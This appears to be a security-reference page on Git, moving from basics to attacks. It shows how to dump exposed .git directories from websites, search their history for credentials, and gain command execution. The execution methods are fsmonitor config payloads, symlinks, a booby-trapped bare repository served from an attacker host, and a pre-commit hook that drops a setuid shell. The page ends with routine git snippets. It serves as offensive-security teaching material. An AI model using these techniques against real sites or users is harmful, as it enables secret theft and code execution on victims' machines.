---
description: >-
  A version control system often saving lots of information about how files were
  changes
---

# Git

## Description

Git is a version control system that allows you to save the state of files. It is often used with source code and published on [Github](https://github.com/). There are a few keywords that Git uses you need to know to understand the terminology:

* **Repositories**: The entirety of your git system, with the files, history, and information. Can be created using `git init`
* **Commits**: "Save states" of the files in your repository. Whenever you change something and you are happy with the change, you can commit it so it's saved as a snapshot that you can later go back to. Can be created using `git commit -m "message"`
* **Branches**: Parallel to your main repository, branches are sidesteps to slowly work on a new feature for example, and then later in time **merge** it into the main branch. Can be created using `git checkout -b newfeature`

All the information about your Git repository gets saved in a `.git` directory that is at the root of your repository. The `git` command interacts with this directory and lots of tools can get information from it. So if you ever find a `.git` directory you'll know the current directory is a Git repository.

To find everything in a repository without having to think of every command, you can use a tool like [GitKraken](https://www.gitkraken.com/) to explore the repository visually. Just open the directory in that tool and you can see a timeline of what commits and branches were made.

## Finding Git on websites

In some cases, you'll find that the website you're testing uses Git by finding a `.git` directory. Normally this should be hidden by a 403 Forbidden for example, but this is not always the case. Sometimes you can see a list of files, or you can directly access `.git/HEAD` instead.

### Web - Directory Listing

When you visit the `.git` directory on the website, and you can see a list of files relating to git, you know that directory listing is on. This makes it really easy to download everything at once recursively and then examine the repository on your own machine.

```shellscript
wget -r http://example.com/.git
```

#### Git-dumper

When a website disables directory listing, but the `.git` directory can still be found with something like `.git/HEAD`, you might be able to use [git-dumper](https://github.com/arthaud/git-dumper) on it to extract all the files without having the need for directory listing. This tool understands the Git file structure and can find all the related files:

{% embed url="https://github.com/arthaud/git-dumper" %}
A tool to dump a git repository to your local machine, without needing directory listing
{% endembed %}

```shellscript
pip install git-dumper
git-dumper http://example.com/.git git/
```

Then use the source code to perform more targeted attacks, or look for secrets, even in history:

<pre class="language-shellscript"><code class="lang-shellscript"><strong>$ git log -p  # Show commits with diffs
</strong>...
+++ b/secret.py
@@ -0,0 +1,85 @@
+access_key_id = "AKIA6CFMOGSLALOPETMB"
+secret_access_key = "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"
+region = "us-east-2"
...
<strong>$ git branch -a  # List all branches
</strong>* master
  development
</code></pre>

The [`trufflehog`](https://github.com/trufflesecurity/trufflehog) tool can also be useful for large repositories where manually searching would take too long. It has a few built-in formats for credentials like private keys or AWS secrets. Run it locally on a cloned repository like this:

<pre class="language-bash"><code class="lang-shellscript"><strong>$ trufflehog git file://.
</strong>Found unverified result 🐷🔑❓
Detector Type: PrivateKey
Raw result: -----BEGIN RSA PRIVATE KEY-----
...
-----END RSA PRIVATE KEY-----
Line: 1
Commit: cb137d3139ab74d7ef5c4460f41c95d89fe3e514
File: id_rsa
Email: root@example.com
# Or on a remote GitHub URL
<strong>$ trufflehog git https://github.com/trufflesecurity/test_keys
</strong># Check out GitHub README for more examples
</code></pre>

{% hint style="info" %}
**Tip**: The `.git/config` file may not be cloned, but if found locally, can contain git credentials used to push and pull to a remote origin. These may be re-used elsewhere or allow you to explore more of the remote git origin.
{% endhint %}

## Attacking Git Commands (RCE)

Git is a very flexible system, allowing many settings to be changed to decide how CLI tools interact with the repository. These configuration variables can allow executing arbitrary commands however when certain git commands are executed. The `core.fsmonitor` variable in `.git/config` is a common one that can be set to a bash command to execute:

{% code title=".git/config" %}
```diff
[core]
        repositoryformatversion = 0
        filemode = true
        bare = false
        logallrefupdates = true
+       fsmonitor = "id | tee /tmp/pwned > /dev/tty"
```
{% endcode %}

<pre class="language-shellscript"><code class="lang-shellscript"><strong>$ git status
</strong>uid=1001(user) gid=1001(user) groups=1001(user)
...
</code></pre>

Many shell extensions like [Starship](https://github.com/starship/starship/issues/3974) use `git` to get the current repository and are vulnerable to this, as well as [Visual Studio Code](https://www.sonarsource.com/blog/securing-developer-tools-git-integrations/#example-of-affected-ide-visual-studio-code) (now only with Trusted Mode). To find such issues, you can create a malicious repository with as many landmines as possible that trigger on different commands. This creates an empty repository with most known ways to execute commands:

{% embed url="https://github.com/jwilk/git-landmine" %}
Create a repository with `.git/config` and `hooks` GIT landmines (`lib/payload` = payload)
{% endembed %}

This same config variable can be set via environment variables:

```bash
export GIT_CONFIG_COUNT=1
export GIT_CONFIG_KEY_0=core.fsmonitor
export GIT_CONFIG_VALUE_0="id | tee /tmp/pwned > /dev/tty"
git status
```

A bunch more techniques like it are described in the following article:

{% embed url="https://nopnop.pro/2026/06/17/exploiting-git-integrations-in-cloud-services/" %}
Various tricks including bare repos, symlinks and argument injection
{% endembed %}

### Symlinks

A little-known feature of git is that symlinks can also be tracked, with **any destination**, even outside the worktree. If some application reads or writes files after cloning a malicious repository, that can follow symlinks and read/write into the broader filesystem.

<pre class="language-bash" data-title="Git repository containing symlinks" data-overflow="wrap"><code class="lang-shellscript">$ git init
<strong>$ ln -s /etc/passwd link
</strong><strong>$ ln -s .git link2
</strong>$ git add .
$ git commit -m "Initial commit"
$ ls -alF
drwxr-xr-x  8 j0r1an j0r1an  4096 Aug  9 17:13 .git/
<strong>lrwxrwxrwx  1 j0r1an j0r1an    11 Aug  9 17:12 link -> /etc/passwd
</strong><strong>lrwxrwxrwx  1 j0r1an j0r1an     4 Aug  9 17:12 link2 -> .git
</strong></code></pre>

{% hint style="info" %}
**Tip**: This combines well with the `fsmonitor` trick. If you can write to `.git/config` this way through `link2/config` in the above example, you'll achieve RCE on the next git command.
{% endhint %}

Most remotes (e.g. GitHub) fully support storing this. They won't be sanitized when you clone from such a source. Applications that automatically clone malicious repositories can miss this fact. This is a great way to get symlinks on the target filesystem.

Git by design also supports updating files. Updating a repository, for example, can swap one file for a symlink. This could let you perform TOCTOU exploits ([#filesystem](../binary-exploitation/race-conditions.md#filesystem "mention")) where you'd normally require low-privilege shell access to write symlinks. With git you can swap them out at will!

### Bare repositories

While most repositories in Git have a `.git` folder containing the metadata, there exists another format where you don't need such a folder: a _bare_ repository. Its contents look like when you're inside a `.git` folder but with just some different options in `config`.

Git recognizes both by first looking for `.git/HEAD`, and if that doesn't exist, checks if the current directory resembles a bare repository (`HEAD`, etc.). We can turn a bare repo into a trap just like regular repo's by making two changes to the config:

{% code overflow="wrap" %}
```diff
[core]
        repositoryformatversion = 0
        filemode = true
-       bare = true
+       bare = false
+       worktree = "worktree"
```
{% endcode %}

The "worktree" is the directory where the actual files are stored that git tracks. We've just told Git it can find that directory at `./worktree`, so we need to create it. To ensure the currently empty directories are kept, we should fill them. What better way than to just create a single commit with our payload in it.

The final process looks something like this with the `sh` payload stored in `worktree/pwn`:

{% code title="Setup" overflow="wrap" %}
```bash
cd $(mktemp -d)
git init --bare
sed -i 's/bare = true/bare = false/' config
echo -e '\tworktree = "worktree"' >> config
mkdir worktree
echo 'id' > worktree/pwn
git add .
git commit -m "Add pwn"
echo -e '\tfsmonitor = "sh pwn>&2;false"' >> config
git init
git add .
git commit -m "Initial commit"
```
{% endcode %}

You can now push this repo to any remote, or host it yourself on `127.0.0.1` with the following command:

{% code title="Attacker host" overflow="wrap" %}
```bash
git daemon --verbose --export-all --base-path=.
```
{% endcode %}

Any victim who now clones this repository and deletes a critical git file like `.git/HEAD` opens themselves up for RCE on the next git command:

<pre class="language-bash" data-title="Victim" data-overflow="wrap"><code class="lang-shellscript">$ git clone git://127.0.0.1/ &#x26;&#x26; cd 127.0.0.1
<strong>$ rm .git/HEAD
</strong>$ git status
uid=1000(user) gid=1000(user) groups=1000(user)
</code></pre>

An idea where this applies to Git wrappers perfectly is with directory deletion/cleanup. In the following example, RyotaK performed a **Race Condition** in deleting a repository where files were deleted **one by one**. This made it possible to trigger a git command while the `.git` directory was deleted, but none of the fake bare repo files were yet.\
They could extend this gap by adding large directories that take a while to delete in between `.git` and our bare repo files (similar to [#increasing-the-window](../binary-exploitation/race-conditions.md#increasing-the-window "mention"), but including timing samples to find the deterministic deletion order and inject one perfect directory).

{% embed url="https://flatt.tech/research/posts/remote-command-execution-in-google-cloud-with-single-directory-deletion/" %}
Race condition in repository cleanup exploitable through fake bare repo
{% endembed %}

### Git Hooks

There is another feature called "hooks" that allow you to run bash scripts when a certain action happens with the repository. When a `git commit` is executed, for example, the `pre-commit` hook gets triggered. If you can write these hooks you can let whoever runs the `git commit` execute arbitrary commands.

You can find these hooks in the `.git/hooks` directory. If you are able to write a `pre-commit` file here, you can put any executable file in its place and it will be run on commit:

{% code title=".git/hooks/pre-commit" %}
```bash
#!/bin/bash
cp /bin/bash /tmp/bash; chmod +xs /tmp/bash
```
{% endcode %}

Then just make sure the file is actually executable with `chmod`:

```shellscript
chmod +x pre-commit
```

## Git Snippets

If you're running a git repository, you might need some complicated actions from time to time. This is a collection of some common actions as commands to quickly copy and paste.

{% code title="Push to remote origin" %}
```shellscript
git remote add origin https://github.com/[username]/[repository].git
git branch -M main  # Switch to main branch for GitHub
git push --set-upstream origin main  # Set the default upstream

git push  # From now on, you can just push
```
{% endcode %}

{% code title="Reset all commits" %}
```shellscript
rm -rf .git
git init
git commit -m "Initial commit"
git push --force  # Force to overwrite existing remote
```
{% endcode %}

{% code title="Undo last commit" %}
```shellscript
# If not pushed yet
git reset --soft HEAD~
# If already pushed
git reset HEAD~  # Use --hard to also throw away the changes in the commit
git push --force
```
{% endcode %}

{% code title="Create and push tag" %}
```shellscript
git tag 0.1.0
git push origin --tags  # Push all tags
# More info: https://stackoverflow.com/a/18223354/10508498
```
{% endcode %}
